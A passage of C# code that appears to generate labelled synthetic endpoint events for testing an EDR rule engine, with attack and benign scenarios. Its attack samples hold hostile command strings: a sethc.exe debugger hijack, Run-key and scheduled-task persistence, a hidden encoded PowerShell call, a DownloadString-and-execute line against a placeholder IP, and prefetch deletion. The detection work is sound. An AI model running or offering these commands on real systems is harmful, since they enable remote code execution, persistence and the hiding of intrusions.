                    prof.CommonImports | (rng.NextDouble() < 0.6 ? PeSuspiciousImportFlags.NetworkHttp : PeSuspiciousImportFlags.None));

                bool hijack = r % 4 == 0;
                var regCtx = MakeBaseCtx("Registry", pid, now, exeName, img, trust, MakeParent(rng, 0.25), rng) with
                {
                    RegistryEventId = 13,
                    TargetArtifact = hijack
                        ? @"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe\Debugger"
                        : $@"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Persist_{r}",
                    ArtifactDetails = hijack ? img : (r % 2 == 0 ? img : @"C:\Windows\System32\cmd.exe /c start " + img),
                    SanitizedCommandLine = img,
                    IsRegistryHijackKey = hijack
                };
                EvaluateAndEmit(outLines, engine, tracker, regCtx, family, label: 1, ref seq);

                var startupTracker = new ProcessRiskTracker(() => now);
                var startupCtx = MakeBaseCtx("FileCreate", pid, now, exeName, img, trust, rng: rng) with
                {
                    TargetArtifact = $@"C:\Users\User\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\boot_{r}.lnk",
                    IsStartupFileCreate = true
                };
                EvaluateAndEmit(outLines, engine, startupTracker, startupCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackMemInjector(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                bool fromUserSpace = r % 2 == 0;
                string img = fromUserSpace ? PickNonStagingUserPath(rng, exeName) : PickStagingPath(rng, exeName);
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = !fromUserSpace && rng.NextDouble() < 0.55;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    rng.NextDouble() < 0.30, hasMotw, hasMotw ? 3 : -1,
                    prof.CommonImports | PeSuspiciousImportFlags.MemoryInject);

                bool unbacked = r % 2 == 0;
                var memCtx = MakeBaseCtx("Memory", pid, now, exeName, img, trust, MakeParent(rng, 0.2), rng) with
                {
                    MemoryEventId = 10,
                    TargetPid = 5500 + r,
                    TargetProcessName = "notepad.exe",
                    TargetImagePath = @"C:\Windows\System32\notepad.exe",
                    GrantedAccess = "0x0028",
                    EffectiveAccessMask = NativeProcessApi.ACCESS_VM_OPERATION | NativeProcessApi.ACCESS_VM_WRITE,
                    CallTrace = unbacked
                        ? @"C:\Windows\SYSTEM32\ntdll.dll+9d204|C:\Windows\System32\KERNELBASE.dll+21f5e|UNKNOWN(000001A4B2001040)"
                        : @"C:\Windows\SYSTEM32\ntdll.dll+9d204|C:\Windows\System32\KERNELBASE.dll+21f5e"
                };
                EvaluateAndEmit(outLines, engine, tracker, memCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackThirdPartySideload(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                string img = $@"C:\Program Files\VendorApp_{r % 4}\{exeName}";
                var prof = PickRealisticBinaryProfile(rng);
                var trust = MakeTrust(true, "ThirdParty", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, false, -1, prof.CommonImports | PeSuspiciousImportFlags.NetworkHttp);

                _ = engine.EvaluateProcessCreate(MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, 0.05), rng), tracker, out _);

                var imgLoadCtx = MakeBaseCtx("ImageLoad", pid, now, exeName, img, trust, rng: rng) with
                {
                    TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\version_{r}.dll"
                };
                EvaluateAndEmit(outLines, engine, tracker, imgLoadCtx, family, label: 1, ref seq);

                bool usesDns = rng.NextDouble() < 0.50;
                string domain = PickAttackC2Domain(rng);
                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                {
                    DestinationIp = PickExternalIp(rng),
                    DestinationPort = usesDns ? "443" : PickC2Port(rng),
                    DestinationHostname = usesDns ? domain : "",
                    RecentDnsDomains = usesDns ? new[] { domain } : Array.Empty<string>(),
                    IsPublicExternalIp = true
                };
                EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackFilelessClr(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                bool fromUserSpace = r % 2 == 0;
                string img = fromUserSpace ? PickNonStagingUserPath(rng, exeName) : PickStagingPath(rng, exeName);
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = !fromUserSpace && rng.NextDouble() < 0.55;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, hasMotw, hasMotw ? 3 : -1, prof.CommonImports | PeSuspiciousImportFlags.NetworkHttp);

                var clrCtx = MakeBaseCtx("DotNetAssemblyLoad", pid, now, exeName, img, trust, MakeParent(rng, 0.3), rng) with
                {
                    TargetArtifact = $"<in-memory:0x{0x1000 + r:X}>",
                    ArtifactDetails = "ModuleFlags=0x2, AssemblyID=0x4412"
                };
                EvaluateAndEmit(outLines, engine, tracker, clrCtx, family, label: 1, ref seq);

                bool usesDns = rng.NextDouble() < 0.45;
                string domain = PickAttackC2Domain(rng);
                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                {
                    DestinationIp = PickExternalIp(rng),
                    DestinationPort = usesDns ? "443" : PickNonStandardPort(rng),
                    DestinationHostname = usesDns ? domain : "",
                    RecentDnsDomains = usesDns ? new[] { domain } : Array.Empty<string>(),
                    IsPublicExternalIp = true
                };
                EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackDnsTunnel(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                bool fromUserSpace = r % 2 == 0;
                string img = fromUserSpace ? PickNonStagingUserPath(rng, exeName) : PickStagingPath(rng, exeName);
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = !fromUserSpace && rng.NextDouble() < 0.55;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, hasMotw, hasMotw ? 3 : -1, prof.CommonImports | PeSuspiciousImportFlags.NetworkHttp);

                var dnsCtx = MakeBaseCtx("DnsQuery", pid, now, exeName, img, trust, MakeParent(rng, 0.2), rng) with
                {
                    TargetArtifact = $"a8f92c7e4b1d09f3e7c6a5b4d3e2f1a098765432.exfil{r}.top",
                    ArtifactDetails = "DNS-туннель/высокоэнтропийный поддомен (len=58, H=4.12)",
                    HasSuspiciousDnsHistory = true
                };
                EvaluateAndEmit(outLines, engine, tracker, dnsCtx, family, label: 1, ref seq);

                var netTracker = new ProcessRiskTracker(() => now);
                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                {
                    DestinationIp = PickExternalIp(rng),
                    DestinationPort = (r % 2 == 0) ? "443" : PickNonStandardPort(rng),
                    DestinationHostname = dnsCtx.TargetArtifact,
                    RecentDnsDomains = new[] { dnsCtx.TargetArtifact },
                    IsPublicExternalIp = true,
                    HasSuspiciousDnsHistory = true
                };
                EvaluateAndEmit(outLines, engine, netTracker, netCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackDropperChain(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                bool fromUserSpace = r % 2 == 0;
                string img = fromUserSpace ? PickNonStagingUserPath(rng, exeName) : PickStagingPath(rng, exeName);
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = rng.NextDouble() < 0.65;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    rng.NextDouble() < 0.45, hasMotw, hasMotw ? 3 : -1,
                    prof.CommonImports | PeSuspiciousImportFlags.NetworkHttp | PeSuspiciousImportFlags.ProcessControl);

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, vulnerableProb: 0.75), rng);
                EvaluateAndEmit(outLines, engine, tracker, procCtx, family, label: 1, ref seq);

                var dropTracker = (r % 2 == 0) ? new ProcessRiskTracker(() => now) : tracker;
                var dropCtx = MakeBaseCtx("FileCreate", pid, now, exeName, img, trust, rng: rng) with
                {
                    TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\stage2_{r}.exe",
                    IsExecutableStagingCreate = true
                };
                EvaluateAndEmit(outLines, engine, dropTracker, dropCtx, family, label: 1, ref seq);

                var delCtx = MakeBaseCtx("FileDelete", pid, now, exeName, img, trust, rng: rng) with
                {
                    TargetArtifact = $@"C:\Windows\Prefetch\{exeName.ToUpperInvariant()}-1234ABCD.pf",
                    IsPrefetchDelete = true
                };
                EvaluateAndEmit(outLines, engine, dropTracker, delCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackMinerPacked(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                bool fromUserSpace = r % 2 == 0;
                string img = fromUserSpace ? PickNonStagingUserPath(rng, exeName) : PickStagingPath(rng, exeName);
                var prof = PickRealisticBinaryProfile(rng, preferPacked: true);
                bool hasMotw = !fromUserSpace && rng.NextDouble() < 0.65;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    true, hasMotw, hasMotw ? 3 : -1,
                    prof.CommonImports | PeSuspiciousImportFlags.Crypto | PeSuspiciousImportFlags.NetworkHttp);

                var dropCtx = MakeBaseCtx("FileCreate", pid, now, exeName, img, trust, MakeParent(rng, 0.2), rng) with
                {
                    TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\pool_{r}.cmd",
                    IsExecutableStagingCreate = true
                };
                EvaluateAndEmit(outLines, engine, tracker, dropCtx, family, label: 1, ref seq);

                bool usesDns = rng.NextDouble() < 0.40;
                string poolDom = $"stratum-eu-{r % 5}.minexmr.top";
                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                {
                    DestinationIp = PickExternalIp(rng),
                    DestinationPort = r % 2 == 0 ? "3333" : "14444",
                    DestinationHostname = usesDns ? poolDom : "",
                    RecentDnsDomains = usesDns ? new[] { poolDom } : Array.Empty<string>(),
                    IsPublicExternalIp = true
                };
                EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackMissingDisk(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                string img = PickStagingPath(rng, exeName);
                var trust = new FileTrustInfo("MISSING_ON_DISK", SignatureInfo.Unsigned, FileMissingOnDisk: true, StaticFeatures: BinaryStaticFeatures.Empty);

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, 0.3), rng);
                EvaluateAndEmit(outLines, engine, tracker, procCtx, family, label: 1, ref seq);

                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                {
                    DestinationIp = PickExternalIp(rng),
                    DestinationPort = PickC2Port(rng),
                    IsPublicExternalIp = true
                };
                EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitAttackPpidSpoof(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 10000 + rng.Next(40000);
                string img = PickStagingPath(rng, exeName);
                var prof = PickRealisticBinaryProfile(rng);
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, true, 3, prof.CommonImports | PeSuspiciousImportFlags.MemoryInject | PeSuspiciousImportFlags.NetworkHttp);

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, 0.1), rng) with
                {
                    IsPpidSpoofed = true,
                    TrueCreatorPid = 7777
                };
                EvaluateAndEmit(outLines, engine, tracker, procCtx, family, label: 1, ref seq);

                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                {
                    DestinationIp = PickExternalIp(rng),
                    DestinationPort = PickNonStandardPort(rng),
                    IsPublicExternalIp = true,
                    IsPpidSpoofed = true
                };
                EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 1, ref seq);
            }
        }

        private static void EmitDualUseLolbinAttacks(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, int runs)
        {
            var msTrustPs = MakeTrust(true, "Microsoft", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", 450_000, 6, 5.9, false, false, -1, PeSuspiciousImportFlags.None);
            var msTrustCmd = MakeTrust(true, "Microsoft", @"C:\Windows\System32\cmd.exe", 289_000, 6, 5.7, false, false, -1, PeSuspiciousImportFlags.None);
            var msTrustReg = MakeTrust(true, "Microsoft", @"C:\Windows\System32\reg.exe", 78_000, 5, 5.5, false, false, -1, PeSuspiciousImportFlags.None);
            var msTrustSch = MakeTrust(true, "Microsoft", @"C:\Windows\System32\schtasks.exe", 315_000, 6, 5.8, false, false, -1, PeSuspiciousImportFlags.None);

            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                int pid = 20000 + rng.Next(30000);

                // 1. Obfuscated PowerShell + AMSI DownloadString
                {
                    var tr = new ProcessRiskTracker(() => now);
                    string cmd = "powershell.exe -NoP -W Hidden -Enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAFMAeQBzAHQAZQBtAC4ATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAA=";
                    var ctx = MakeBaseCtx("ProcessCreate", pid, now, "powershell.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", msTrustPs, MakeParent(rng, 0.5)) with
                    {
                        RawCommandLine = cmd,
                        SanitizedCommandLine = cmd
                    };
                    EvaluateAndEmit(outLines, engine, tr, ctx, "dualuse_ps", label: 1, ref seq);

                    var amsiCtx = MakeBaseCtx("AmsiScriptBlock", pid, now, "powershell.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", msTrustPs) with
                    {
                        RawCommandLine = cmd,
                        TargetArtifact = "IEX_DownloadString",
                        ArtifactDetails = "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://198.51.100.22/a.ps1')"
                    };
                    EvaluateAndEmit(outLines, engine, tr, amsiCtx, "dualuse_ps", label: 1, ref seq);
                }

                // 2. reg.exe / schtasks.exe persistence
                {
                    var tr = new ProcessRiskTracker(() => now);
                    string cmd = @"reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v SysUpd /t REG_SZ /d C:\Users\Public\upd.exe /f";
                    var ctx = MakeBaseCtx("ProcessCreate", pid + 1, now, "reg.exe", @"C:\Windows\System32\reg.exe", msTrustReg, MakeParent(rng, 0.4)) with
                    {
                        RawCommandLine = cmd,
                        SanitizedCommandLine = cmd
                    };
                    EvaluateAndEmit(outLines, engine, tr, ctx, "dualuse_reg", label: 1, ref seq);
                }

                {
                    var tr = new ProcessRiskTracker(() => now);
                    string cmd = @"schtasks.exe /create /tn UpdaterTask /tr C:\Users\User\AppData\Local\Temp\payload.exe /sc onlogon";
                    var ctx = MakeBaseCtx("ProcessCreate", pid + 2, now, "schtasks.exe", @"C:\Windows\System32\schtasks.exe", msTrustSch, MakeParent(rng, 0.4)) with
                    {
                        RawCommandLine = cmd,
                        SanitizedCommandLine = cmd
                    };
                    EvaluateAndEmit(outLines, engine, tr, ctx, "dualuse_schtasks", label: 1, ref seq);
                }

                // 3. cmd.exe vulnerable parent script + artifact deletion
                {
                    var tr = new ProcessRiskTracker(() => now);
                    string cmd = @"cmd.exe /c del /f /q C:\Users\User\AppData\Local\Temp\stage.exe";
                    var ctx = MakeBaseCtx("ProcessCreate", pid + 3, now, "cmd.exe", @"C:\Windows\System32\cmd.exe", msTrustCmd, MakeParent(rng, 0.7)) with
                    {
                        RawCommandLine = cmd,
                        SanitizedCommandLine = cmd
                    };
                    EvaluateAndEmit(outLines, engine, tr, ctx, "dualuse_cmd", label: 1, ref seq);
                }
            }
        }

        // ---------------- BENIGN GENERATORS ----------------

        private static void EmitBenignTrustedDirVpnOrNet(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            string[] benignDomains = { "vpn-gateway.example.net", "api.cloudflare.com", "edge.cdn.example.org", "relay.wire.example.com" };
            string[] stdPorts = { "443", "80", "53", "8443" };
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 30000 + rng.Next(25000);
                string img = $@"C:\Program Files\NetClient_{r % 3}\{exeName}";
                var prof = PickRealisticBinaryProfile(rng);
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, false, -1, prof.CommonImports | PeSuspiciousImportFlags.NetworkHttp);

                bool hasDns = rng.NextDouble() < 0.70;
                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng) with
                {
                    DestinationIp = PickExternalIp(rng),
                    DestinationPort = stdPorts[r % stdPorts.Length],
                    DestinationHostname = hasDns ? benignDomains[r % benignDomains.Length] : "",
                    RecentDnsDomains = hasDns ? new[] { benignDomains[r % benignDomains.Length] } : Array.Empty<string>(),
                    IsPublicExternalIp = true
                };
                EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 0, ref seq);
            }
        }

        private static void EmitBenignUserSpaceDevTool(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            string[] devDirs = { @"C:\Users\User\Tools", @"C:\Users\User\source\repos\bin", @"C:\Users\User\AppData\Local\Temp\DevBuild" };
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 30000 + rng.Next(25000);
                string img = Path.Combine(devDirs[r % devDirs.Length], exeName);
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = rng.NextDouble() < 0.40;
                PeSuspiciousImportFlags imp = prof.CommonImports;
                if (rng.NextDouble() < 0.35) imp |= PeSuspiciousImportFlags.NetworkHttp;

                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, hasMotw, hasMotw ? 3 : -1, imp);

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng) with
                {
                    RawCommandLine = $"\"{img}\" --check --verbose",
                    SanitizedCommandLine = $"\"{img}\" --check --verbose"
                };
                EvaluateAndEmit(outLines, engine, tracker, procCtx, family, label: 0, ref seq);

                if (r % 3 == 0)
                {
                    var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                    {
                        DestinationIp = "13.107.42.14",
                        DestinationPort = "443",
                        DestinationHostname = "api.github.com",
                        RecentDnsDomains = new[] { "api.github.com", "registry.npmjs.org" },
                        IsPublicExternalIp = true
                    };
                    EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 0, ref seq);
                }
            }

            // Легитимная архивация в Temp без raw-IP C2, canary и персистентности
            for (int r = 0; r < runs / 2; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 35000 + rng.Next(20000);
                string img = Path.Combine(devDirs[r % devDirs.Length], exeName);
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = r % 2 == 0;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, hasMotw, hasMotw ? 3 : -1, prof.CommonImports);

                _ = engine.EvaluateProcessCreate(MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng), tracker, out _);
                var archCtx = MakeBaseCtx("FileCreate", pid, now, exeName, img, trust, rng: rng) with
                {
                    TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\BenignArchiveWork_{r}\bundle.zip",
                    IsArchiveStagingCreate = true
                };
                EvaluateAndEmit(outLines, engine, tracker, archCtx, family, label: 0, ref seq);
            }
        }

        private static void EmitBenignUserSpacePluginLoad(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            // Hard-negative для stage_image_load / has_sideloaded_dll:
            // Неподписанный локальный dev/mod/portable хост загружает локальную неподписанную DLL-библиотеку
            // из пользовательского каталога БЕЗ C2, БЕЗ персистентности, БЕЗ инъекций и БЕЗ уязвимого родителя.
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 30000 + rng.Next(25000);
                string img = (r % 2 == 0)
                    ? $@"C:\Users\User\Tools\PluginHost_{r % 3}\{exeName}"
                    : $@"C:\Games\ModRuntime_{r % 3}\{exeName}";
                var prof = PickRealisticBinaryProfile(rng);
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, false, -1, prof.CommonImports);

                var imgLoadCtx = MakeBaseCtx("ImageLoad", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng) with
                {
                    TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\PluginCache_{r % 4}\native_ext_{r}.dll"
                };
                EvaluateAndEmit(outLines, engine, tracker, imgLoadCtx, family, label: 0, ref seq);
            }
        }

        private static void EmitBenignInstallerMotwOverlay(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 30000 + rng.Next(25000);
                string img = r % 2 == 0 ? $@"C:\Users\User\Downloads\{exeName}" : $@"C:\Users\User\AppData\Local\Temp\{exeName}";
                var prof = PickRealisticBinaryProfile(rng, preferPacked: true);
                PeSuspiciousImportFlags imp = prof.CommonImports;
                if (rng.NextDouble() < 0.35) imp |= PeSuspiciousImportFlags.NetworkHttp;

                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    true, true, 3, imp);

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng);
                EvaluateAndEmit(outLines, engine, tracker, procCtx, family, label: 0, ref seq);
            }
        }

        private static void EmitBenignUpdaterThirdParty(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 30000 + rng.Next(25000);
                string img = $@"C:\Users\User\AppData\Local\Programs\App_{r % 3}\{exeName}";
                var prof = PickRealisticBinaryProfile(rng);
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, false, -1, prof.CommonImports | PeSuspiciousImportFlags.NetworkHttp);

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng);
                EvaluateAndEmit(outLines, engine, tracker, procCtx, family, label: 0, ref seq);

                bool hasDns = rng.NextDouble() < 0.85;
                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                {
                    DestinationIp = "104.18.22.45",
                    DestinationPort = "443",
                    DestinationHostname = hasDns ? "updates.vendor.example.com" : "",
                    RecentDnsDomains = hasDns ? new[] { "updates.vendor.example.com", "cdn.vendor.example.com" } : Array.Empty<string>(),
                    IsPublicExternalIp = true
                };
                EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 0, ref seq);
            }
        }

        private static void EmitBenignGameHelper(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 30000 + rng.Next(25000);
                string img = $@"C:\Games\StudioApp\{exeName}";
                var prof = PickRealisticBinaryProfile(rng);
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, false, -1, prof.CommonImports | PeSuspiciousImportFlags.NetworkHttp);

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng);
                EvaluateAndEmit(outLines, engine, tracker, procCtx, family, label: 0, ref seq);

                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                {
                    DestinationIp = "162.254.193.45",
                    DestinationPort = "443",
                    DestinationHostname = "cdn.steampowered.com",
                    RecentDnsDomains = new[] { "cdn.steampowered.com" },
                    IsPublicExternalIp = true
                };
                EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 0, ref seq);
            }
        }

        private static void EmitBenignElectronHelper(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 30000 + rng.Next(25000);
                string img = $@"C:\Users\User\AppData\Local\Programs\Workspace\{exeName}";
                var prof = PickRealisticBinaryProfile(rng);
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, false, -1, prof.CommonImports | PeSuspiciousImportFlags.NetworkHttp);

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng);
                EvaluateAndEmit(outLines, engine, tracker, procCtx, family, label: 0, ref seq);

                var netCtx = MakeBaseCtx("Network", pid, now, exeName, img, trust, rng: rng) with
                {
                    DestinationIp = "142.250.74.46",
                    DestinationPort = "443",
                    DestinationHostname = "sync.googleapis.com",
                    RecentDnsDomains = new[] { "sync.googleapis.com", "fonts.gstatic.com" },
                    IsPublicExternalIp = true
                };
                EvaluateAndEmit(outLines, engine, tracker, netCtx, family, label: 0, ref seq);
            }
        }

        private static void EmitBenignPortableUtility(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 30000 + rng.Next(25000);
                string img = r % 2 == 0 ? $@"C:\Users\User\PortableApps\{exeName}" : $@"C:\Users\User\Downloads\Tools\{exeName}";
                var prof = PickRealisticBinaryProfile(rng);
                bool hasMotw = rng.NextDouble() < 0.5;
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, hasMotw, hasMotw ? 3 : -1, prof.CommonImports);

                var procCtx = MakeBaseCtx("ProcessCreate", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng);
                EvaluateAndEmit(outLines, engine, tracker, procCtx, family, label: 0, ref seq);
            }
        }

        private static void EmitBenignFileCleanupThirdParty(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 30000 + rng.Next(25000);
                string img = $@"C:\Program Files (x86)\VendorSuite\{exeName}";
                var prof = PickRealisticBinaryProfile(rng);
                var trust = MakeTrust(true, "ThirdParty", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, false, -1, prof.CommonImports | PeSuspiciousImportFlags.NetworkHttp);

                var delCtx = MakeBaseCtx("FileDelete", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng) with
                {
                    TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\cache_item_{r}.dat"
                };
                EvaluateAndEmit(outLines, engine, tracker, delCtx, family, label: 0, ref seq);
            }
        }

        private static void EmitBenignSignedOemService(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            (string Name, string Path)[] sysTargets =
            {
                ("winlogon.exe", @"C:\Windows\System32\winlogon.exe"),
                ("csrss.exe", @"C:\Windows\System32\csrss.exe"),
                ("caesarsensor.exe", @"C:\ProgramData\CaesarEDR\bin\Sensor\CaesarSensor.exe")
            };
            var servicesParent = ("services.exe", @"C:\Windows\System32\services.exe",
